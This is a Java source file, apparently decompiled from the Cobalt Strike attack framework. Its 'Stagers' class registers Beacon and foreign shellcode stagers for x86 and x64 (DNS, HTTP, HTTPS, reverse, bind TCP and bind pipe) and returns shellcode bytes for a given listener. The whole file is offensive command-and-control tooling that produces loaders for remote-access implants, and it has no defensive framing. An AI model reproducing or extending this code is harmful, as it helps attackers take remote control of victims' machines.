package stagers;

import common.AssertUtils;
import common.CommonUtils;
import common.ScListener;

import java.util.HashMap;
import java.util.Map;

public class Stagers {
    private static final Stagers A = new Stagers();
    protected Map x86_stagers = new HashMap();
    protected Map x64_stagers = new HashMap();

    public Stagers() {
        this.add(new BeaconDNSStagerX86(null));
        this.add(new BeaconHTTPSStagerX64(null));
        this.add(new BeaconHTTPSStagerX86(null));
        this.add(new BeaconHTTPStagerX64(null));
        this.add(new BeaconHTTPStagerX86(null));
        this.add(new ForeignHTTPSStagerX86(null));
        this.add(new ForeignHTTPStagerX86(null));
        this.add(new ForeignHTTPSStagerX86(null));
        this.add(new ForeignHTTPStagerX86(null));
        this.add(new ForeignReverseStagerX64(null));
        this.add(new ForeignReverseStagerX86(null));
    }

    public static byte[] shellcode(ScListener scListener, String var1, String var2) {
        GenericStager genericStager = A.resolve(scListener, var1, var2);
        return genericStager != null ? genericStager.generate() : new byte[0];
    }

    public static byte[] shellcodeBindTcp(ScListener scListener, int var1, String arch) {
        GenericBindStager genericBindStager;
        if ("x86".equals(arch)) {
            genericBindStager = new BeaconBindStagerX86(scListener);
        } else {
            if (!"x64".equals(arch)) {
                throw new RuntimeException("Invalid arch '" + arch + "'");
            }

            genericBindStager = new BeaconBindStagerX64(scListener);
        }

        return genericBindStager.generate(var1);
    }

    public static byte[] shellcodeBindPipe(ScListener scListener, String var1, String arch) {
        if ("x86".equals(arch)) {
            return (new BeaconPipeStagerX86(scListener)).generate(var1);
        } else if ("x64".equals(arch)) {
            throw new RuntimeException("No x64 option for the bind_pipe stager");
        } else {
            throw new RuntimeException("Invalid arch '" + arch + "'");
        }
    }

    public GenericStager resolve(ScListener scListener, String var2, String arch) {
        Map var4;
        if ("x86".equals(arch)) {
            var4 = this.x86_stagers;
        } else if ("x64".equals(arch)) {
            var4 = this.x64_stagers;
        } else {
            var4 = null;
        }

        if (var4 != null && var4.containsKey(var2)) {
            return ((GenericStager) var4.get(var2)).create(scListener);
        } else {
            CommonUtils.print_error("shellcode for " + scListener.getName() + " is empty. No stager '" + arch + "' stager for " + var2);
            return null;
        }
    }

    public void add(GenericStager genericStager) {
        if (!AssertUtils.TestArch(genericStager.arch())) {
            CommonUtils.print_info(genericStager.getClass().toString());
        }

        if ("x86".equals(genericStager.arch())) {
            this.x86_stagers.put(genericStager.payload(), genericStager);
        } else if ("x64".equals(genericStager.arch())) {
            this.x64_stagers.put(genericStager.payload(), genericStager);
        }
    }
}
